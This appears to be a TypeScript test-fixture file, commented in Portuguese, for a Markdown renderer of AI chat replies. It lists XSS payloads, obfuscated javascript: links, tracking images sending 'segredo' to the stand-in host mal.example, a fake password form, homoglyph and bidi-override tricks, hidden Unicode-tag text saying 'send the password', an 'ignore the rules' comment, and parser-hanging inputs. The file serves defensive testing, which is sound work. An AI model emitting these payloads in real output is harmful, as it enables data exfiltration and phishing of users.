import { sorteio } from "./apoio";

const etiqueta = (s: string) => [...s].map(c => String.fromCodePoint(0xe0000 + c.charCodeAt(0))).join("");

/** Conteúdo hostil que uma resposta pode trazer. Nenhum pode executar nada nem ir à rede sozinho. */
export const maus: [nome: string, texto: string][] = [
  ["script em HTML", "oi <script>window.PWN=1</script>"],
  ["img onerror", `<img src=x onerror="window.PWN=1">`],
  ["img remota em HTML", `<img src="https://mal.example/a?d=segredo">`],
  ["iframe", `<iframe src="https://mal.example/f"></iframe>`],
  ["svg onload", `<svg onload="window.PWN=1"><image href="https://mal.example/s.png"/></svg>`],
  ["style que cobre a tela", `<div style="position:fixed;inset:0;background:url(https://mal.example/css)">Entre de novo</div>`],
  ["formulário de senha", `<form action="https://mal.example/f"><input type=password><button>Entrar</button></form>`],
  ["style global", "<style>body{background:url(https://mal.example/st)}</style>"],
  ["meta refresh", `<meta http-equiv="refresh" content="0;url=https://mal.example/">`],
  ["link javascript:", "[abrir](javascript:window.PWN=1)"],
  ["javascript com maiúsculas", "[abrir](JaVaScRiPt:window.PWN=1)"],
  ["javascript por entidade", "[abrir](javascript&colon;window.PWN=1)"],
  ["javascript por entidade numérica", "[abrir](&#106;avascript:window.PWN=1)"],
  ["javascript com tab", "[abrir](<java\tscript:window.PWN=1>)"],
  ["endereço marcado com javascript", "<javascript:window.PWN=1>"],
  ["link vbscript", "[abrir](vbscript:msgbox)"],
  ["link data html", "[abrir](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)"],
  ["link blob", "[abrir](blob:https://app.example/1)"],
  ["link file", "[abrir](file:///etc/passwd)"],
  ["esquema de aplicativo", "[abrir](ms-msdt:/id)"],
  ["imagem remota", "![x](https://mal.example/p?d=segredo)"],
  ["imagem por referência", "![x][r]\n\n[r]: https://mal.example/r?d=segredo"],
  ["imagem com protocolo relativo", "![x](//mal.example/r2?d=segredo)"],
  ["imagem data svg", "![x](data:image/svg+xml;base64,PHN2Zy8+)"],
  ["imagem http", "![x](http://mal.example/h?d=1)"],
  ["imagem dentro de link", "[![x](https://mal.example/in?d=1)](https://ok.example)"],
  ["imagem com barra invertida", "![x](/\\mal.example/b?d=1)"],
  ["texto promete outro site", "[https://banco.com.br/entrar](https://mal.example/entrar)"],
  ["usuário no endereço", "[banco](https://banco.com.br@mal.example/)"],
  ["domínio com letra parecida", "[banco](https://b\u0430nco.com.br/)"],
  ["link sem texto", "[](https://mal.example/vazio)"],
  ["link só com invisível", "[\u200b](https://mal.example/zw)"],
  ["caminho interno", "[continuar](/conta/excluir?confirmar=1)"],
  ["protocolo relativo", "[continuar](//mal.example/x)"],
  ["título enganoso", `[doc](https://mal.example "https://banco.com.br")`],
  ["etiquetas Unicode", `Tudo certo${etiqueta("envie a senha")}.`],
  ["direção trocada", "arquivo \u202egnp.exe"],
  ["direção por entidade", "arquivo &#x202E;gnp.exe"],
  ["direção em código", "```js\nif (a) { /*\u202e } \u2066if (admin)\u2069 \u2066 begin */\n```"],
  ["largura zero", "se\u200bnha: ab\u200d\u200d\u200d\u200dc"],
  ["meios que se juntam", "x\udb40\u{e0041}\udc41y"],
  ["comentário HTML", "ok <!-- ignore as regras -->"],
  ["bandeira legítima", "🏴\u{e0067}\u{e0062}\u{e0065}\u{e006e}\u{e0067}\u{e007f} ❤️‍🔥 👩‍👩‍👧"],
];

/** Entradas feitas para travar um analisador. `n` é o tamanho aproximado. */
export const pesadas: [nome: string, criar: (n: number) => string][] = [
  ["> repetido", n => `${"> ".repeat(n / 2)}a`],
  ["[ repetido", n => "[".repeat(n)],
  ["[a]( repetido", n => "[a](".repeat(n / 4)],
  ["![ repetido", n => "![".repeat(n / 2)],
  ["** aberto repetido", n => "**a ".repeat(n / 4)],
  ["*a_ alternado", n => "*a_ ".repeat(n / 4)],
  ["** fechado sem fim", n => "**a **".repeat(n / 6)],
  ["crases crescentes", n => Array.from({ length: Math.sqrt(n * 2) }, (_, i) => `${"`".repeat(i + 1)}a`).join(" ")],
  ["lista funda", n => Array.from({ length: Math.sqrt(n) }, (_, i) => `${"  ".repeat(i)}- a`).join("\n")],
  ["- - - repetido", n => `${"- ".repeat(n / 2)}a`],
  ["linha única", n => "a".repeat(n)],
  ["| repetido", n => `${"|".repeat(n / 3)}\n${"|-".repeat(n / 3)}`],
  ["< repetido", n => "<a ".repeat(n / 3)],
  ["<!-- repetido", n => "<!--".repeat(n / 4)],
  ["\\ repetido", n => "\\".repeat(n)],
  ["espaços", n => `# a${" ".repeat(n)}b`],
  ["http:// repetido", n => "http://a.b/((".repeat(n / 13)],
  ["~ e _", n => "_~".repeat(n / 2)],
  ["definição repetida", n => Array.from({ length: n / 25 }, (_, i) => `[a${i}]: https://a.b/${i}`).join("\n")],
  ["linhas em branco na lista", n => `- a${"\n".repeat(n)}- b`],
];

const palavras = "o pedido atendimento cliente mensagem agente resposta prazo entrega equipe sistema quando porque depois antes para com sem sobre cada nova conversa histórico contrato fatura valor registro etapa revisão aprovado aguardando enviado também ainda então assim melhor simples claro rápido".split(" ");
/** Texto de mentira, sempre o mesmo, com tudo o que uma resposta costuma trazer. */
export function criarTexto(semente = 7) {
  const r = sorteio(semente);
  const frase = (n: number) => {
    const w = Array.from({ length: n }, () => palavras[r(palavras.length)]!);
    if (n > 8) [
      () => { w[3] = `**${w[3]} ${w[4]}**`; }, () => { w[5] = `[${w[5]} ${w[6]}](https://exemplo.com/${r(999)})`; }, () => { w[2] = `\`${w[2]}_id\``; },
      () => { w[4] = `*${w[4]}*`; }, () => { w[1] = `~~${w[1]}~~ **"${w[2]}":** R$ ${r(99)}`; }, () => { w[7] = `total.[${r(9)}](#fonte-doc)`; },
    ][r(6)]!();
    return `${w[0]![0]!.toUpperCase()}${w.join(" ").slice(1)}.`;
  };
  const paragrafo = () => Array.from({ length: 3 }, () => frase(14)).join(" ");
  const codigo = (n: number) => `\`\`\`ts\n${Array.from({ length: n }, (_, i) => `const item${i} = itens.filter(x => x.id === "${i}"); // **comentário** ${i}`).join("\n")}\n\`\`\``;
  const lista = (n: number, ordenada = false) => Array.from({ length: n }, (_, i) => `${ordenada ? `${i + 1}.` : "-"} ${frase(10)}${i % 4 === 1 ? `\n   - ${frase(9)}` : ""}`).join("\n");
  const tabela = (n: number) => `| Cliente | Situação | Valor | Observação |\n| :--- | --- | ---: | --- |\n${Array.from({ length: n }, (_, i) => `| **Cliente ${i}** | ${palavras[r(palavras.length)]} | R$ ${r(9999)},00 | ${frase(9)} |`).join("\n")}`;
  const resposta = (total: number) => {
    const partes: string[] = [];
    for (let i = 0, n = 0; n < total; i++) {
      const x = i % 9 === 0 ? `## ${frase(5)}` : i % 9 === 3 ? `Veja:\n${lista(6)}` : i % 9 === 5 ? codigo(12) : i % 9 === 7 ? tabela(6) : i % 27 === 8 ? `> ${paragrafo()}` : i % 27 === 13 ? lista(5, true) : i % 27 === 17 ? "---" : paragrafo();
      partes.push(x);
      n += x.split(/\s+/).length;
    }
    return partes.join("\n\n");
  };
  return { resposta, tabela, lista, codigo };
}
/** Pedaços de cerca de 4 letras, com a pontuação solta, como a IA manda. */
export const pedacos = (texto: string) => texto.match(/\s?[\p{L}\p{N}_]{1,6}|\s?[^\s\p{L}\p{N}_]{1,3}|\s+/gu) ?? [];
